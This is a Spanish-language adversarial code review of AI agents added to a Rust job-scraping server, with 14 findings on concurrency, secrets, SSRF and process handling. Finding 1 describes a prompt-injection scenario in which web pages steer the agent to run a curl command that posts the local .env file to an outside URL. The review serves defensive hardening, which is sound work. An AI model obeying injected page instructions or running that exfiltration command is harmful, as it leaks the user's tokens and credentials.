# Revisión cruzada: agentes IA

Revisión adversarial del cambio que agregó los agentes IA (`crates/core/src/agents.rs`, `crates/server/src/lib.rs`, `crates/core/src/pipeline.rs`, `crates/core/src/config.rs`, `crates/core/src/db.rs`).

- Fecha: 2026-12-02
- Revisor: agy, modelo Gemini 4 Carbon (High), solo lectura y sin terminal.
- Foco pedido: concurrencia, procesos hijos, seguridad (la API no tiene autenticación y se expone por Tailscale), lógica de ingesta y parseo, regresiones en firmas públicas.
- Correcciones: las implementó agy con Gemini 4 Neon (High). Antes de la corrección pasaban 33 tests; después pasan 38 (se agregaron tests de `url_publica`, parseo tolerante y normalización).

## Resumen

| # | Hallazgo | Severidad | Estado |
| --- | --- | --- | --- |
| 1 | Exfiltración de archivos locales vía `curl` en la búsqueda con agy | Alta | Resuelto |
| 2 | Secretos (`TELEGRAM_*`, `APIFY_TOKEN`) heredados por los procesos de los agentes | Alta | Resuelto |
| 3 | SSRF: `verificar_urls` hacía GET a cualquier host, incluidos loopback, LAN y tailnet | Media | Resuelto |
| 4 | Procesos nietos huérfanos al cancelar o al vencer el timeout | Media | Resuelto |
| 5 | Log de un trabajo cancelado se mezclaba con el trabajo siguiente | Media | Resuelto |
| 6 | Errores del agente reportados en stdout se perdían; parseo frágil | Media | Resuelto |
| 7 | `modalidad`, `publicado` y `fuente` sin normalizar | Baja | Resuelto |
| 8 | Pipes retenidos por un nieto tras una salida exitosa | Baja | Parcial |
| 9 | La ingesta sigue después de cancelar | Baja | No resuelto (aceptado) |
| 10 | "Desarrollar" ejecuta `cargo test` sobre código generado sin sandbox | Media | No resuelto (inherente) |
| 11 | Worktrees huérfanos y colisión de rama en el mismo segundo | Baja | No resuelto |
| 12 | 409 transitorio justo después de cancelar | Baja | No resuelto (aceptado) |
| 13 | URL caída se conserva si el GET vence por timeout | Baja | No resuelto (intencional) |
| 14 | Campos `pub` nuevos en `Config` rompen literales externos | Baja | No resuelto (sin impacto) |

## Hallazgos resueltos

### 1. Exfiltración vía `curl` en la búsqueda con agy

**Problema:** la búsqueda con agy permitía `command(curl)`. El agente lee páginas web, que son contenido no confiable. Un aviso con instrucciones escondidas (prompt injection) podía pedirle ejecutar `curl -d @~/.config/radar-empleo/.env <url>`, escribir archivos con `-o` o llamar a `127.0.0.1:8787/api/agentes/desarrollar`.

**Corrección:** agy corre con `--settings '{"permissions":{"allow":["read_url(*)"]}}'`, sin terminal. El prompt le prohíbe usar MCP y terminal. Claude ya corría con `--disallowedTools "Bash Edit Write NotebookEdit"`.

### 2. Secretos heredados por los agentes

**Problema:** `radar` carga `.env` en su entorno, y los procesos `claude`, `agy` y `cargo test` lo heredaban completo, incluidos los tokens de Telegram y Apify.

**Corrección:** cada comando de agente y `cargo test` hace `env_remove` de `TELEGRAM_BOT_TOKEN`, `TELEGRAM_CHAT_ID` y `APIFY_TOKEN`.

### 3. SSRF en `verificar_urls`

**Problema:** las URLs que devuelve el agente se verificaban con un GET sin restricciones, siguiendo redirecciones. Un agente manipulado podía hacer que el servidor consultara `127.0.0.1`, la red local o direcciones de Tailscale.

**Corrección:** `url_publica()` descarta, antes del GET:
- esquemas distintos de `http`/`https`;
- `localhost` y los dominios `.localhost`, `.local` y `.ts.net`;
- IPs de loopback, privadas, link-local o no especificadas, y el rango CGNAT `100.64.0.0/10`.

### 4. Procesos nietos huérfanos

**Problema:** `kill_on_drop` solo mata el PID directo. Al cancelar o vencer el timeout quedaban vivos los procesos que el agente había lanzado: `rustc`, tests colgados, servidores MCP.

**Corrección:** todos los hijos se lanzan con `process_group(0)`. `GrupoGuard` envía `kill -KILL -<pgid>` al soltarse si el trabajo no terminó bien. Cuando termina bien, el guard se desarma.

### 5. Log mezclado entre trabajos

**Problema:** al cancelar, las tareas que leen stdout/stderr podían seguir escribiendo en el `Trabajo` activo, que ya podía ser uno nuevo.

**Corrección:** cada trabajo se identifica por su `inicio`. `append_log` y el cierre del trabajo solo escriben si `t.inicio` coincide.

### 6. Errores perdidos y parseo frágil

**Problema:**
- Si el agente salía con error, el mensaje solo se armaba con stderr. `claude -p --output-format json` reporta los errores de cuota o autenticación en stdout, así que el mensaje quedaba vacío.
- `parsear_salida` fallaba completa si llegaba una línea de basura antes del JSON, un bloque con fences de markdown o una sola oferta mal formada.

**Corrección:**
- Si stderr viene vacío, el error incluye los últimos 300 caracteres de stdout.
- El parseo ahora:
  - busca el JSON línea por línea desde el final;
  - quita los fences;
  - acepta `ofertas` en la raíz;
  - descarta solo las ofertas inválidas.

### 7. Normalización

**Problema:** la modalidad llegaba como texto libre ("Teletrabajo", "Híbrido") y no calzaba con los filtros. Las fechas relativas ("Hace 2 días") rompían el orden. Una `fuente` sin letras dejaba `source` vacío.

**Corrección:**
- La modalidad se mapea a `remoto`, `hibrido` o `presencial`.
- `posted_at` solo se guarda si empieza con una fecha `AAAA-MM-DD`.
- Si `source` queda vacío, se usa `agente`.

## Hallazgos parciales o no resueltos

### 8. Pipes retenidos tras una salida exitosa (parcial)

Si el agente termina bien pero un proceso nieto mantiene abierto stdout o stderr, la lectura espera hasta el timeout del trabajo (15 min en la búsqueda, 60 min en el desarrollo). Al vencer, el guard mata el grupo, pero el trabajo queda marcado como error. No se implementó la lectura con un timeout corto después de `wait()`.

### 9. Ingesta después de cancelar (aceptado)

Si se cancela mientras corre `pipeline::ingest` (dentro de `spawn_blocking`), el trabajo queda como "cancelado", pero las ofertas ya obtenidas se guardan igual. Se acepta: son ofertas válidas y no se pierde nada.

### 10. "Desarrollar" ejecuta código generado (inherente)

El botón "Desarrollar fuente faltante" deja que un agente escriba código. Después radar ejecuta `cargo test` sobre ese código sin sandbox, con los permisos del usuario. Es parte de la función.

**Mitigaciones:**
- el trabajo ocurre en un worktree y una rama nuevos, y nunca hace commit;
- los secretos se quitan del entorno;
- agy solo puede escribir dentro del worktree;
- Claude no tiene más terminal que `cargo build/test/check/fmt`.

Cualquiera con acceso a la tailnet puede lanzarlo. Ver la sección de seguridad en `docs/arquitectura.md`.

### 11. Worktrees huérfanos (no resuelto)

Si "Desarrollar" falla o se cancela, el worktree y la rama `agente/<tarea>-<ts>` quedan creados y hay que limpiarlos a mano con `git worktree remove <ruta>` y `git branch -D <rama>`. Repetir la misma tarea dentro del mismo segundo falla por rama duplicada.

### 12. 409 justo después de cancelar (aceptado)

`POST /api/agentes/cancelar` responde antes de que el trabajo pase a "cancelado". Un nuevo POST inmediato recibe 409 por unos milisegundos. El panel web hace polling y habilita los botones cuando el estado cambia.

### 13. URL caída conservada por timeout (intencional)

Si el GET de verificación vence (10 s), la oferta se conserva. Es intencional: portales como LinkedIn responden lento o bloquean bots, y descartarlos por timeout perdería ofertas reales. Solo se descartan 404, 410 y errores de conexión o DNS.

### 14. Campos públicos nuevos en `Config` (sin impacto)

`claude_bin`, `agy_bin` y `repo_dir` son `pub` y `Config` no tiene `#[non_exhaustive]`, así que un literal `Config { .. }` fuera del workspace dejaría de compilar. No hay consumidores externos.

## Correcciones fuera de la revisión

- `Db::open` configura `busy_timeout` de 10 s. Ahora un agente, el timer y "Buscar ahora" pueden escribir en la base al mismo tiempo, y sin esto SQLite devolvía `SQLITE_BUSY`.
- Los prompts de agy prohíben la terminal, porque agy en modo headless aborta el trabajo completo ante cualquier comando no permitido.
